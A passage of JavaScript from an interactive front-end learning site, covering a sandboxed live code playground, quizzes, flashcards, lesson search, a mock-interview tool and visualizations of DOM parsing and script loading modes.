  const row=document.createElement('div');row.className='pgl '+(d.t||'log');row.textContent=(Array.isArray(d.a)?d.a:[String(d.a)]).join(' ');out.appendChild(row);out.scrollTop=out.scrollHeight;});
function playground(body,spec){
  const id='pg'+(++PGN);const tabs=['html','css','js'].filter(k=>spec[k]!=null);
  const cur={html:spec.html||'',css:spec.css||'',js:spec.js||''};let tab=spec.tab&&tabs.includes(spec.tab)?spec.tab:tabs[0];
  body.innerHTML=`<p class="viz-t">${esc(spec.title||'Live playground')}</p><p class="viz-s">${esc(spec.sub||'Edit the code. The preview re-runs as you type.')}</p>
  <div class="pg"><div class="pg-ed"><div class="pg-tabs" role="tablist">${tabs.map(k=>`<button role="tab" class="pg-tab" data-k="${k}" aria-selected="${k===tab}">${k.toUpperCase()}</button>`).join('')}<span style="flex:1"></span><button class="btn" data-a="reset" style="min-height:32px;padding:4px 10px;font-size:13px">Reset</button></div><textarea spellcheck="false" aria-label="Code editor"></textarea></div>
  <div class="pg-out"><iframe data-pg="${id}" sandbox="allow-scripts allow-forms" title="Playground preview" style="height:${spec.h||260}px"></iframe><div class="pg-con"><div class="pg-ch">Console</div><div data-pgout="${id}" class="pg-log"></div></div></div></div>`;
  const ta=body.querySelector('textarea'),fr=body.querySelector('iframe'),out=body.querySelector(`[data-pgout="${id}"]`);ta.value=cur[tab];
  const run=()=>{out.innerHTML='';const doc='<!doctype html><meta charset="utf-8"><style>body{font:15px/1.5 system-ui,sans-serif;margin:14px;color:#14161f;background:#fff}button,input,select,textarea{font:inherit}'+cur.css+'<\/style><body>'+cur.html+
    '<script>(function(){var s=function(t,a){try{parent.postMessage({pg:"'+id+'",t:t,a:[].map.call(a,function(x){try{return (x&&typeof x==="object")?JSON.stringify(x):String(x)}catch(e){return String(x)}})},"*")}catch(e){}};["log","warn","error","info"].forEach(function(k){var o=console[k];console[k]=function(){s(k,arguments);try{o.apply(console,arguments)}catch(e){}}});window.addEventListener("error",function(e){s("error",[e.message])});window.addEventListener("unhandledrejection",function(e){s("error",["Unhandled rejection: "+(e.reason&&e.reason.message||e.reason)])});})();<\/script><script>'+cur.js+'<\/script>';
    fr.srcdoc=doc;};
  let deb;ta.oninput=()=>{cur[tab]=ta.value;clearTimeout(deb);deb=setTimeout(run,450);};
  ta.onkeydown=e=>{if(e.key==='Tab'&&!e.shiftKey&&!e.ctrlKey){e.preventDefault();const s=ta.selectionStart;ta.setRangeText('  ',s,ta.selectionEnd,'end');ta.oninput();}};
  body.querySelector('.pg-tabs').onclick=e=>{const b=e.target.closest('[data-k]');if(b){tab=b.dataset.k;body.querySelectorAll('.pg-tab').forEach(x=>x.setAttribute('aria-selected',x===b));ta.value=cur[tab];return;}if(e.target.closest('[data-a=reset]')){cur.html=spec.html||'';cur.css=spec.css||'';cur.js=spec.js||'';ta.value=cur[tab];run();}};
  run();
}

function checks(host,list){
  const st={};
  const draw=()=>{host.innerHTML=list.map((q,qi)=>{const a=st[qi];return `<div class="qcard ck"><p class="qp">${esc(q.q)}</p><div class="qopts">${q.o.map((o,oi)=>{let c='qopt';if(a!=null){if(oi===q.a)c+=' right';else if(oi===a)c+=' wrong';}return `<button class="${c}" data-q="${qi}" data-o="${oi}"${a!=null?' disabled':''}>${esc(o)}</button>`}).join('')}</div>${a!=null?`<p class="qex"><b>${a===q.a?'Correct.':'Not quite.'}</b> ${esc(q.e)}</p>`:''}</div>`}).join('');};
  host.onclick=e=>{const b=e.target.closest('.qopt');if(b&&!b.disabled){st[b.dataset.q]=+b.dataset.o;draw();}};
  draw();
}

function lessonBody(x){
  const P=[];
  if(x.why)P.push(`<div class="why" id="l-why"><h2 class="lh">Why it matters</h2><div class="prose">${x.why}</div></div>`);
  if(x.model)P.push(`<div class="model" id="l-model"><h2 class="lh">Mental model</h2><div class="prose">${x.model}</div></div>`);
  P.push(`${x.why?'<h2 class="lh" id="l-how">How it works</h2>':''}<div class="prose">${x.body}</div>`);
  [x.viz].concat(x.viz2||[]).filter(Boolean).forEach(v=>P.push(`<div class="viz" data-viz="${v}"></div>`));
  if(x.play)P.push(`<h2 class="lh" id="l-try">Try it yourself</h2><div class="viz" data-play="${x.id}"></div>`);
  if(x.check)P.push(`<h2 class="lh" id="l-check">Check yourself</h2><div data-check="${x.id}"></div>`);
  if(x.pitfalls)P.push(`<h2 class="lh" id="l-pit">Common pitfalls</h2><div class="pits">${x.pitfalls.map(p=>`<div class="pit"><b>${p[0]}</b><p>${p[1]}</p></div>`).join('')}</div>`);
  if(x.iq)P.push(`<h2 class="lh" id="l-iq">Interview questions</h2><p class="lbl" style="margin:-4px 0 10px">Answer out loud first, then open each one to compare.</p>${x.iq.map(q=>`<details class="iq"><summary>${q[0]}</summary><div class="prose">${q[1]}</div></details>`).join('')}`);
  if(x.take)P.push(`<div class="take" id="l-take"><h2 class="lh">Key takeaways</h2><ol>${x.take.map(t=>`<li>${t}</li>`).join('')}</ol></div>`);
  return P.join('');
}
function onThisPage(x){
  if(!x.why)return'';
  const L=[['l-why','Why'],['l-model','Mental model',x.model],['l-how','How it works'],['l-try','Playground',x.play],['l-check','Check',x.check],['l-pit','Pitfalls',x.pitfalls],['l-iq','Interview Qs',x.iq],['l-take','Takeaways',x.take]].filter(r=>r.length<3||r[2]);
  return `<nav class="toc otp" aria-label="On this page">${L.map(r=>`<a href="#${r[0]}" data-go="${r[0]}">${r[1]}</a>`).join('')}</nav>`;
}
function mountLesson(){
  document.querySelectorAll('[data-play]').forEach(h=>{const x=LES[h.dataset.play];if(x&&x.play)try{playground(h,x.play)}catch(e){console.error(e)}});
  document.querySelectorAll('[data-check]').forEach(h=>{const x=LES[h.dataset.check];if(x&&x.check)checks(h,x.check)});
}

const CKEY='fe-cards-v1';let CM={};try{CM=JSON.parse(localStorage.getItem(CKEY)||'{}')||{}}catch(e){CM={}}
const saveCM=()=>{try{localStorage.setItem(CKEY,JSON.stringify(CM))}catch(e){}};
function cardsPage(m){
  return `<header class="lhead band"><div class="wrap"><nav class="crumbs" aria-label="Breadcrumb"><a href="${H('home')}">Home</a><span>/</span><a href="${H(m.id)}">${m.n}. ${esc(m.title)}</a><span>/</span><span>Flashcards</span></nav><p class="mnum">Module ${m.n} review</p><h1>Flashcards: ${esc(m.title)}</h1><p class="lead" style="margin:12px 0 0">${m.cards.length} cards drawn from the lessons. Recall the answer before you flip. Space flips, arrow keys move.</p></div></header>
  <section class="band"><div class="wrap" id="fcbox"></div></section>
  <nav class="pnav" aria-label="Flashcard navigation"><a href="${H(m.id)}"><span>Back to</span><b>${esc(m.title)} overview</b></a><a href="${H('quiz-'+m.id)}" style="text-align:right"><span>Then</span><b>Take the quiz</b></a></nav>`;
}
function mountCards(m){
  const box=$('#fcbox');if(!box)return;const mk=CM[m.id]||(CM[m.id]={});
  let order=m.cards.map((c,i)=>i),i=0,flip=false,only=false;
  const list=()=>only?order.filter(k=>mk[m.cards[k].id]==='again'):order;
  const draw=()=>{const L=list();if(i>=L.length)i=Math.max(0,L.length-1);const c=m.cards[L[i]];const know=Object.values(mk).filter(v=>v==='know').length,again=Object.values(mk).filter(v=>v==='again').length;
    box.innerHTML=`<div class="metric" style="max-width:820px"><div><span>Known</span><b style="color:var(--ok)">${know}</b></div><div><span>To review</span><b style="color:var(--acc)">${again}</b></div><div><span>Unseen</span><b>${m.cards.length-know-again}</b></div></div>
    <div class="ctrls"><button class="btn" data-a="shuffle">Shuffle</button><button class="btn" data-a="only" aria-pressed="${only}">Only "review again" (${again})</button><button class="btn" data-a="resetm">Reset marks</button></div>
    ${!c?'<div class="out">No cards in this filter. Turn the filter off to see all cards.</div>':`<div class="fc${flip?' flipped':''}" tabindex="0" role="button" aria-label="Flashcard. Press to flip." data-a="flip"><div class="fc-in"><div class="fc-face fc-front"><span class="fc-tag">${c.k} · ${esc(c.h)}</span><p>${c.f}</p><span class="fc-hint">Tap or press Space to reveal</span></div><div class="fc-face fc-back"><span class="fc-tag">Answer</span><p>${c.b}</p>${mk[c.id]?`<span class="badge ${mk[c.id]==='know'?'ok':'bad'}">${mk[c.id]==='know'?'marked known':'marked to review'}</span>`:''}</div></div></div>
    <div class="ctrls" style="justify-content:center;margin-top:14px"><button class="btn" data-a="prev">Previous</button><button class="btn" data-a="again">Review again</button><button class="btn pri" data-a="know">I knew it</button><button class="btn" data-a="next">Next</button></div><p class="lbl" style="text-align:center">Card ${i+1} of ${L.length}</p>`}`;};
  const act=a=>{const L=list();const c=m.cards[L[i]];
    if(a==='flip')flip=!flip;else if(a==='next'){i=(i+1)%Math.max(1,L.length);flip=false;}else if(a==='prev'){i=(i-1+L.length)%Math.max(1,L.length);flip=false;}
    else if(a==='know'||a==='again'){if(c){mk[c.id]=a;saveCM();}if(!(only&&a==='know'))i=(i+1)%Math.max(1,L.length);flip=false;}
    else if(a==='shuffle'){for(let k=order.length-1;k>0;k--){const j=Math.floor(Math.random()*(k+1));[order[k],order[j]]=[order[j],order[k]];}i=0;flip=false;}
    else if(a==='only'){only=!only;i=0;flip=false;}else if(a==='resetm'){for(const k in mk)delete mk[k];saveCM();}
    draw();const f=box.querySelector('.fc');if(f&&a!=='only'&&a!=='shuffle'&&a!=='resetm')f.focus({preventScroll:true});};
  box.onclick=e=>{const t=e.target.closest('[data-a]');if(t)act(t.dataset.a);};
  box.onkeydown=e=>{if(e.target.closest('.fc')&&(e.key===' '||e.key==='Enter')){e.preventDefault();act('flip');}else if(e.key==='ArrowRight')act('next');else if(e.key==='ArrowLeft')act('prev');};
  draw();
}

if(PATHMODE){
  document.addEventListener('click',e=>{if(e.defaultPrevented||e.button||e.metaKey||e.ctrlKey||e.shiftKey||e.altKey)return;const a=e.target.closest('a[href]');if(!a||a.target||a.hasAttribute('download'))return;const u=new URL(a.href,location.href);if(u.origin!==location.origin||!u.pathname.startsWith(BASE)||u.hash)return;e.preventDefault();if(u.pathname!==location.pathname){history.pushState(null,'',u.pathname);route();}});
  window.addEventListener('popstate',route);
}

let RAILOBS=null;
const slug=t=>t.toLowerCase().replace(/<[^>]+>/g,'').replace(/[^a-z0-9]+/g,'-').replace(/^-|-$/g,'').slice(0,48);
function buildRail(x){
  const rail=$('.rail'),main=$('.doc-main');if(!rail||!main)return;
  const hs=[...main.querySelectorAll('h2.lh, .prose h3, .viz-t')].filter(h=>!h.closest('.qcard'));
  const seen=new Set();
  hs.forEach(h=>{if(!h.id){let id='s-'+slug(h.textContent);while(seen.has(id)||document.getElementById(id))id+='-2';h.id=id;}seen.add(h.id);h.style.scrollMarginTop='84px';});
  const words=main.querySelector('.sec')?main.querySelector('.sec').textContent.split(/\s+/).length:0;
  rail.innerHTML=`<p>On this page</p><ol>${hs.map(h=>`<li><a href="#${h.id}" data-go="${h.id}" class="${h.tagName==='H2'?'':'sub3'}">${esc((t=>t.charAt(0).toUpperCase()+t.slice(1))(h.textContent.replace(/^Animated: |^Live /,'')))}</a></li>`).join('')}</ol><div class="meta">${x.mod.title} · Lesson ${x.k}<br>${words.toLocaleString('en-IN')} words${x.cards?` · ${x.cards.length} flashcards`:''}</div>`;
  if(RAILOBS)RAILOBS.disconnect();
  if(!('IntersectionObserver' in window))return;
  const links=new Map([...rail.querySelectorAll('a')].map(a=>[a.dataset.go,a]));
  RAILOBS=new IntersectionObserver(es=>{es.forEach(e=>{if(e.isIntersecting){rail.querySelectorAll('a.on').forEach(a=>a.classList.remove('on'));const a=links.get(e.target.id);if(a)a.classList.add('on');}});},{rootMargin:'-80px 0px -70% 0px'});
  hs.forEach(h=>RAILOBS.observe(h));
}
function enhanceCode(){
  document.querySelectorAll('#main pre').forEach(p=>{if(p.querySelector('.copy')||p.closest('.pg')||p.classList.contains('nocopy'))return;const b=document.createElement('button');b.className='copy';b.type='button';b.textContent='Copy';b.setAttribute('aria-label','Copy code');
    b.onclick=async()=>{const c=p.querySelector('code')||p;try{await navigator.clipboard.writeText(c.innerText);b.textContent='Copied';}catch(e){b.textContent='Select and copy';}setTimeout(()=>{b.textContent='Copy'},1600);};p.appendChild(b);});
}

function curTheme(){const r=document.documentElement,u=r.getAttribute('data-ui');if(u==='light'||u==='dark')return u;const t=r.getAttribute('data-theme');if(t==='light'||t==='dark')return t;return window.matchMedia&&matchMedia('(prefers-color-scheme: dark)').matches?'dark':'light';}
function applyTheme(n){const r=document.documentElement;r.setAttribute('data-ui',n);r.style.colorScheme=n;syncThemeBtn();}
function syncThemeBtn(){const b=$('#theme-btn');if(!b)return;const t=curTheme();b.setAttribute('data-mode',t);b.setAttribute('aria-label',t==='dark'?'Switch to light theme':'Switch to dark theme');b.title=b.getAttribute('aria-label');}
document.addEventListener('click',e=>{if(!e.target.closest('#theme-btn'))return;const n=curTheme()==='dark'?'light':'dark';applyTheme(n);try{localStorage.setItem('fe-theme',n)}catch(err){}});
try{const st=localStorage.getItem('fe-theme');if(st==='light'||st==='dark')applyTheme(st);}catch(e){}
new MutationObserver(()=>{const u=document.documentElement.getAttribute('data-ui');if(u&&document.documentElement.style.colorScheme!==u)document.documentElement.style.colorScheme=u;syncThemeBtn();}).observe(document.documentElement,{attributes:true,attributeFilter:['data-theme','data-ui','style']});
if(window.matchMedia)matchMedia('(prefers-color-scheme: dark)').addEventListener('change',syncThemeBtn);
syncThemeBtn();

let SIDX=null,SSEL=0,SRES=[];
const strip=h=>String(h||'').replace(/<[^>]+>/g,' ').replace(/&lt;/g,'<').replace(/&gt;/g,'>').replace(/&amp;/g,'&').replace(/&quot;/g,'"').replace(/\s+/g,' ').trim();
function sIndex(){
  if(SIDX)return SIDX;SIDX=[];
  M.forEach(m=>{
    SIDX.push({id:m.id,t:m.title,meta:'Module '+m.n+' overview',mod:m,tx:(m.lead+' '+m.meta).toLowerCase(),raw:m.lead});
    m.secs.forEach(x=>{const raw=strip([x.why,x.model,x.body,(x.pitfalls||[]).map(p=>p[0]+' '+p[1]).join(' '),(x.iq||[]).map(q=>q[0]+' '+q[1]).join(' '),(x.take||[]).join(' ')].join(' '));
      const g=m.groups.find(gr=>gr[1].includes(x));SIDX.push({id:x.id,t:x.h,meta:`${m.title} · ${x.k}${g?' · '+g[0]:''}`,mod:m,tx:raw.toLowerCase(),raw});});
    SIDX.push({id:'questions-'+m.id,t:m.title+' interview questions',meta:qCount(m)+' questions with answers',mod:m,tx:'all questions and answers mock interview',raw:''});
    SIDX.push({id:'quiz-'+m.id,t:m.title+' quiz',meta:m.quiz.length+' questions',mod:m,tx:m.quiz.map(q=>q.q+' '+q.e).join(' ').toLowerCase(),raw:''});
    if(m.cards.length)SIDX.push({id:'cards-'+m.id,t:m.title+' flashcards',meta:m.cards.length+' cards',mod:m,tx:m.cards.map(c=>strip(c.f+' '+c.b)).join(' ').toLowerCase(),raw:''});
  });return SIDX;
}
function sQuery(q){
  const toks=q.toLowerCase().split(/[^a-z0-9#.:@-]+/).filter(t=>t.length>1);if(!toks.length)return[];
  const out=[];for(const e of sIndex()){const tl=e.t.toLowerCase();let sc=0,ok=true;
    for(const t of toks){const inT=tl.includes(t);const n=e.tx.split(t).length-1;if(!inT&&!n){ok=false;break;}sc+=(inT?12:0)+Math.min(n,6);}
    if(!ok)continue;if(tl.includes(q.toLowerCase().trim()))sc+=25;if(e.id===e.mod.id)sc+=2;out.push({e,sc});}
  return out.sort((a,b)=>b.sc-a.sc).slice(0,14).map(r=>r.e);
}
function snippet(e,q){if(!e.raw)return'';const toks=q.toLowerCase().split(/[^a-z0-9#.:@-]+/).filter(t=>t.length>1);const lr=e.raw.toLowerCase();let at=-1;for(const t of toks){at=lr.indexOf(t);if(at>=0)break;}
  if(at<0)return esc(e.raw.slice(0,140));const st=Math.max(0,at-50);let s=(st?'…':'')+e.raw.slice(st,st+170)+'…';s=esc(s);for(const t of toks){s=s.replace(new RegExp('('+t.replace(/[.*+?^${}()|[\]\\]/g,'\\$&')+')','ig'),'<mark>$1</mark>');}return s;}
function openSearch(){if(!__haveAll()){__loadAll().then(openSearch,__fail);return;}
  let ov=$('#search');
  if(!ov){ov=document.createElement('div');ov.id='search';ov.className='search';ov.setAttribute('role','dialog');ov.setAttribute('aria-modal','true');ov.setAttribute('aria-label','Search lessons');
    ov.innerHTML=`<div class="sbox"><div class="sin"><svg width="18" height="18" viewBox="0 0 24 24" aria-hidden="true"><circle cx="11" cy="11" r="7" stroke="currentColor" stroke-width="2" fill="none"/><path d="M20 20l-3.5-3.5" stroke="currentColor" stroke-width="2" stroke-linecap="round"/></svg><input type="search" placeholder="Search ${M.reduce((t,m)=>t+m.secs.length,0)} lessons: event loop, CORS, useEffect…" aria-label="Search lessons" autocomplete="off" spellcheck="false"><kbd>Esc</kbd></div><ul class="sres" role="listbox"></ul><div class="sfoot"><span><kbd>↑</kbd> <kbd>↓</kbd> to move</span><span><kbd>Enter</kbd> to open</span><span><kbd>Esc</kbd> to close</span></div></div>`;
    document.body.appendChild(ov);
    const inp=ov.querySelector('input'),ul=ov.querySelector('.sres');
    const draw=()=>{const q=inp.value;SRES=q.trim()?sQuery(q):M.map(m=>sIndex().find(e=>e.id===m.id));SSEL=Math.min(SSEL,Math.max(0,SRES.length-1));
      ul.innerHTML=SRES.length?SRES.map((e,i)=>`<li><a href="${H(e.id)}" data-sid="${e.id}" role="option" aria-selected="${i===SSEL}" style="--mc:${MC(e.mod.id)}"><span class="st"><i></i>${esc(e.t)}</span><span class="sm">${esc(e.meta)}</span>${q.trim()?`<span class="sn">${snippet(e,q)}</span>`:''}</a></li>`).join(''):`<li class="sempty">No lessons match "${esc(q)}". Try a shorter or different word.</li>`;
      const s=ul.querySelector('[aria-selected=true]');if(s)s.scrollIntoView({block:'nearest'});};
    inp.oninput=()=>{SSEL=0;draw();};
    inp.onkeydown=e=>{if(e.key==='ArrowDown'){e.preventDefault();SSEL=Math.min(SRES.length-1,SSEL+1);draw();}else if(e.key==='ArrowUp'){e.preventDefault();SSEL=Math.max(0,SSEL-1);draw();}else if(e.key==='Enter'&&SRES[SSEL]){e.preventDefault();goTo(SRES[SSEL].id);}};
    ov.addEventListener('click',e=>{if(e.target===ov){closeSearch();return;}const a=e.target.closest('[data-sid]');if(a){e.preventDefault();goTo(a.dataset.sid);}});
    ov.addEventListener('keydown',e=>{if(e.key==='Escape'){e.preventDefault();closeSearch();}});
    ov._draw=draw;
  }
  ov.hidden=false;ov._ret=document.activeElement;const inp=ov.querySelector('input');inp.select();SSEL=0;ov._draw();inp.focus();
}
function closeSearch(){const ov=$('#search');if(!ov||ov.hidden)return;ov.hidden=true;if(ov._ret&&ov._ret.focus)ov._ret.focus();}
function goTo(id){closeSearch();if(PATHMODE){history.pushState(null,'',H(id));route();}else{if(location.hash.slice(1)===id){window.scrollTo(0,0);}else location.hash=id;}}
document.addEventListener('click',e=>{if(e.target.closest('#search-btn,[data-open-search]')){e.preventDefault();openSearch();}});
document.addEventListener('keydown',e=>{const t=e.target,typing=t&&(t.tagName==='INPUT'||t.tagName==='TEXTAREA'||t.tagName==='SELECT'||t.isContentEditable);
  if((e.ctrlKey||e.metaKey)&&e.key.toLowerCase()==='k'){e.preventDefault();openSearch();}
  else if(e.key==='/'&&!typing){e.preventDefault();openSearch();}});
// "All interview questions" page for each module, and the mock interview.
const QKEY='fe-iq-v1';let QM={};try{QM=JSON.parse(localStorage.getItem(QKEY)||'{}')||{}}catch(e){QM={}}
const saveQM=()=>{try{localStorage.setItem(QKEY,JSON.stringify(QM))}catch(e){}};
const qKey=(s,q)=>s.id+':'+strip(q[0]).slice(0,60);
const shuffle=a=>{for(let i=a.length-1;i>0;i--){const j=Math.floor(Math.random()*(i+1));[a[i],a[j]]=[a[j],a[i]];}return a;};
let MOCKSET=null;

function questionsPage(m){
  const n=qCount(m);
  return `<header class="lhead"><nav class="crumbs" aria-label="Breadcrumb"><a href="${H('home')}">Home</a><span>/</span><a href="${H(m.id)}">${m.n}. ${esc(m.title)}</a><span>/</span><span>Interview questions</span></nav><h1>${n} ${esc(m.title)} interview questions</h1><p class="lead">Answer out loud first, then open each one to compare.</p>
  <div class="ctrls" style="margin-top:20px"><button class="cta" data-mock="${m.id}">Start a mock interview</button></div></header>
  <div class="sec iqp"><div class="iq-bar"><input type="text" id="iq-find" placeholder="Filter questions, for example “cache”" aria-label="Filter questions" autocomplete="off"><button class="btn" id="iq-all" aria-pressed="false">Show all answers</button></div><p class="lbl" id="iq-count" role="status"></p>
  ${m.secs.map(s=>`<section class="iq-g"><h2><a href="${H(s.id)}">${esc(s.h)}</a></h2>${s.iq.map(q=>`<details class="iq"><summary><span>${q[0]}</span></summary><div class="prose">${q[1]}</div></details>`).join('')}</section>`).join('')}</div>`;
}
function mountQuestions(m){
  const f=$('#iq-find'),all=$('#iq-all'),c=$('#iq-count'),gs=[...document.querySelectorAll('.iq-g')].map(g=>({g,t:g.querySelector('h2').textContent.toLowerCase(),d:[...g.querySelectorAll('.iq')].map(e=>({e,t:e.textContent.toLowerCase()}))}));
  const run=()=>{const w=f.value.toLowerCase().split(/\s+/).filter(Boolean);let n=0;gs.forEach(x=>{let k=0;x.d.forEach(d=>{const ok=w.every(t=>d.t.includes(t)||x.t.includes(t));d.e.hidden=!ok;if(ok)k++;});x.g.hidden=!k;n+=k;});c.textContent=!w.length?'':n?n+(n===1?' question matches':' questions match'):'No questions match. Try a shorter word.';};
  f.oninput=run;
  all.onclick=()=>{const o=all.getAttribute('aria-pressed')!=='true';document.querySelectorAll('.iq-g .iq').forEach(d=>{d.open=o;});all.setAttribute('aria-pressed',o);all.textContent=o?'Hide all answers':'Show all answers';};
}

function mountMock(){
  const box=$('#mock');if(!box)return;
  let mods=new Set(MOCKSET?[MOCKSET]:['js','react']),count=10,missed=false,list=[],i=0,open=false,res=[],t0=0,tick=null;MOCKSET=null;
  const pool=()=>M.filter(m=>mods.has(m.id)).flatMap(m=>m.secs.flatMap(s=>s.iq.map(q=>({m,s,q,k:qKey(s,q)})))).filter(x=>!missed||QM[x.k]==='again');
  const stop=()=>{clearInterval(tick);tick=null;};
  const intro=on=>{const p=box.parentElement.querySelector('.prose');if(p)p.hidden=!on;};
  const clock=s=>Math.floor(s/60)+':'+String(s%60).padStart(2,'0');
  const focusH=()=>{const h=box.querySelector('h2');if(h){h.tabIndex=-1;h.focus({preventScroll:true});h.scrollIntoView({block:'nearest'});}};
  function setup(){
    stop();intro(true);const n=pool().length,again=M.flatMap(m=>m.secs.flatMap(s=>s.iq.map(q=>qKey(s,q)))).filter(k=>QM[k]==='again').length;
    box.innerHTML=`<h2>Choose your topics</h2><div class="mk-mods" role="group" aria-label="Topics">${M.map(m=>`<button data-m="${m.id}" aria-pressed="${mods.has(m.id)}" style="--mc:${MC(m.id)}">${esc(m.title)}</button>`).join('')}</div>
    <h2>How many questions?</h2><div class="pl-tabs" role="group" aria-label="Number of questions">${[5,10,20].map(c=>`<button data-c="${c}" aria-pressed="${c===count}">${c}</button>`).join('')}</div>
    ${again||missed?`<label class="mk-again"><input type="checkbox" id="mk-missed"${missed?' checked':''}> Only questions I need to review (${again} saved)</label>`:''}
    <p style="margin:26px 0 0"><button class="cta" data-start${n?'':' disabled'}>${n?`Start with ${Math.min(count,n)} ${Math.min(count,n)===1?'question':'questions'}`:'Start'}</button></p>${n?'':`<p class="lbl" role="status">${mods.size?'You have no saved questions in these topics.':'Choose at least one topic.'}</p>`}`;
  }
  function start(l){intro(false);list=l;i=0;res=[];ask();}
  function ask(){
    const x=list[i];open=false;t0=Date.now();stop();
    box.innerHTML=`<div class="mk-top"><span>Question ${i+1} of ${list.length}</span><span class="mk-t" aria-hidden="true">0:00</span></div><div class="mk-bar" aria-hidden="true"><i style="width:${i/list.length*100}%"></i></div>
    <div class="mk-card"><p class="lbl">${esc(x.m.title)}</p><h2>${x.q[0]}</h2><div id="mk-a"><p class="mk-tip">Say your answer out loud, as you would to an interviewer. Aim for one to two minutes.</p><button class="cta" data-show>Show the answer</button></div></div><p style="margin-top:18px"><button class="btn" data-end>End interview</button></p>`;
    const el=box.querySelector('.mk-t');tick=setInterval(()=>{if(!el.isConnected){stop();return;}el.textContent=clock(Math.round((Date.now()-t0)/1000));},1000);focusH();
  }
  function show(){
    stop();open=true;const x=list[i];x.sec=Math.round((Date.now()-t0)/1000);
    $('#mk-a').innerHTML=`<div class="prose mk-ans" tabindex="-1">${x.q[1]}</div><p class="lbl"><a href="${H(x.s.id)}">From the lesson: ${esc(x.s.h)}</a></p><h3>How did you do?</h3><div class="mk-rate"><button class="btn" data-r="know">Got it</button><button class="btn" data-r="part">Partly</button><button class="btn" data-r="again">Missed it</button></div>`;
    $('#mk-a .mk-ans').focus({preventScroll:true});
  }
  function rate(r){const x=list[i];res.push({x,r});if(r==='know')delete QM[x.k];else QM[x.k]='again';saveQM();i++;if(i<list.length)ask();else end();}
  function end(){
    stop();if(!res.length){setup();return;}
    const g=res.filter(r=>r.r==='know').length,w=res.filter(r=>r.r!=='know'),avg=Math.round(res.reduce((t,r)=>t+r.x.sec,0)/res.length);
    box.innerHTML=`<h2>${g===res.length?'You got all '+g+' right':'You got '+g+' of '+res.length}</h2><p class="lead" style="margin:6px 0 0">Average time before showing the answer: ${clock(avg)}.${w.length?' The questions below are saved for review.':''}</p>
    ${w.length?`<ul class="mk-list">${w.map(r=>`<li><b>${r.x.q[0]}</b><span>${r.r==='part'?'Partly':'Missed'}. Read <a href="${H(r.x.s.id)}">${esc(r.x.s.h)}</a></span></li>`).join('')}</ul>`:''}
    <div class="hero-actions">${w.length?`<button class="cta" data-retry>Try these ${w.length===1?'again':w.length+' again'}</button>`:''}<button class="cta${w.length?' ghost':''}" data-new>New interview</button></div>`;focusH();
  }
  box.onclick=e=>{const b=e.target.closest('button');if(!b)return;const d=b.dataset;
    if(d.m){mods.has(d.m)?mods.delete(d.m):mods.add(d.m);setup();box.querySelector(`[data-m="${d.m}"]`).focus();}
    else if(d.c){count=+d.c;setup();box.querySelector(`[data-c="${d.c}"]`).focus();}
    else if('start' in d)start(shuffle(pool()).slice(0,count));else if('show' in d)show();else if(d.r)rate(d.r);else if('end' in d)end();
    else if('retry' in d)start(shuffle(res.filter(r=>r.r!=='know').map(r=>r.x)));else if('new' in d)setup();};
  box.onchange=e=>{if(e.target.id==='mk-missed'){missed=e.target.checked;setup();$('#mk-missed')?.focus();}};
  setup();
}
document.addEventListener('click',e=>{const b=e.target.closest('[data-mock]');if(b){MOCKSET=b.dataset.mock||null;goTo('mock-interview');}});
VIZ.dom=el=>{
  const b=hd(el,'Watch the parser build, and repair, a tree','Switch between valid markup and invalid nesting. Dashed nodes are text; pink nodes were created by error recovery.');
  const flow=`<div class="flow" style="margin-bottom:16px"><div class="chip">Bytes<small>3C 70 3E</small></div><span class="arw">→</span><div class="chip">Characters<small>&lt;p&gt;</small></div><span class="arw">→</span><div class="chip">Tokens<small>StartTag p</small></div><span class="arw">→</span><div class="chip">Nodes<small>HTMLParagraphElement</small></div><span class="arw">→</span><div class="chip hot">DOM tree<small>live, queryable</small></div></div>`;
  const ex={
    valid:{src:'<body>\n  <h1>Hello</h1>\n  <p>Hi there</p>\n</body>',t:['html',[['head',[]],['body',[['h1',[['"Hello"',[],'txt']]],['p',[['"Hi there"',[],'txt']]]]]]],n:'Valid markup maps one-to-one onto the tree. The parser still adds html and head for you, even though the source never wrote them.'},
    bad:{src:'<body>\n  <p><div>Hi</div></p>\n</body>',t:['html',[['head',[]],['body',[['p',[],'warn'],['div',[['"Hi"',[],'txt']]],['p',[],'warn']]]]],n:'A div can’t live inside a p, so the parser closes the first p early and turns the stray </p> into a new empty paragraph. A React tree that expected p > div now mismatches on hydration.'},
    table:{src:'<table>\n  <tr><td>A</td></tr>\n</table>',t:['html',[['head',[]],['body',[['table',[['tbody',[['tr',[['td',[['"A"',[],'txt']]]]]],'warn']]]]]]],n:'Rows written straight inside a table get an implied tbody. If JSX writes table > tr without tbody, React warns because the browser inserted a node React doesn’t know about.'}
  };
  const tree=n=>`<li><span class="node ${n[2]||'el'}">${esc(n[2]==='txt'?n[0]:'<'+n[0]+'>')}</span>${n[1].length?'<ul>'+n[1].map(tree).join('')+'</ul>':''}</li>`;
  b.innerHTML=flow;
  const box=document.createElement('div');
  const draw=k=>{const e=ex[k];box.innerHTML=`<div style="display:grid;grid-template-columns:repeat(auto-fit,minmax(240px,1fr));gap:16px"><div><p class="lbl" style="margin:0 0 6px">Source</p><pre style="margin:0"><code>${esc(e.src)}</code></pre></div><div><p class="lbl" style="margin:0 0 6px">Resulting DOM</p><ul class="tree">${tree(e.t)}</ul></div></div><div class="step-note">${esc(e.n)}</div>`;};
  segs(b,'Markup',[['valid','Valid'],['bad','p containing div'],['table','table without tbody']],'valid',draw);
  b.appendChild(box);draw('valid');
};

VIZ.scripts=el=>{
  const b=hd(el,'How each script type interacts with parsing','Pick a loading mode. Purple is HTML parsing, teal is downloading, pink is executing. The dashed line is DOMContentLoaded.');
  const C={p:'var(--c1)',f:'var(--c2)',e:'var(--c3)'};
  const D={
    classic:{p:[[0,30],[65,100]],f:[[30,55]],e:[[55,65]],d:100,n:'The parser stops at the tag, waits for the download and execution, then resumes. The gap in the purple bar is time the page can’t render.'},
    async:{p:[[0,50],[60,100]],f:[[15,50]],e:[[50,60]],d:100,n:'The download runs alongside parsing. The script executes the moment it arrives, pausing the parser only while it runs. Order between async scripts isn’t guaranteed: fine for analytics, wrong for dependent code.'},
    defer:{p:[[0,80]],f:[[15,45]],e:[[80,90]],d:92,n:'Downloads in parallel, executes after parsing, in document order, before DOMContentLoaded. The best default for app scripts in head.'},
    module:{p:[[0,80]],f:[[15,32],[34,50]],e:[[80,90]],d:92,n:'Deferred by default. It also fetches its import graph (the second download), runs in strict mode, and only ever executes once. Add async to run it as soon as it’s ready.'}
  };
  const lanes=document.createElement('div');
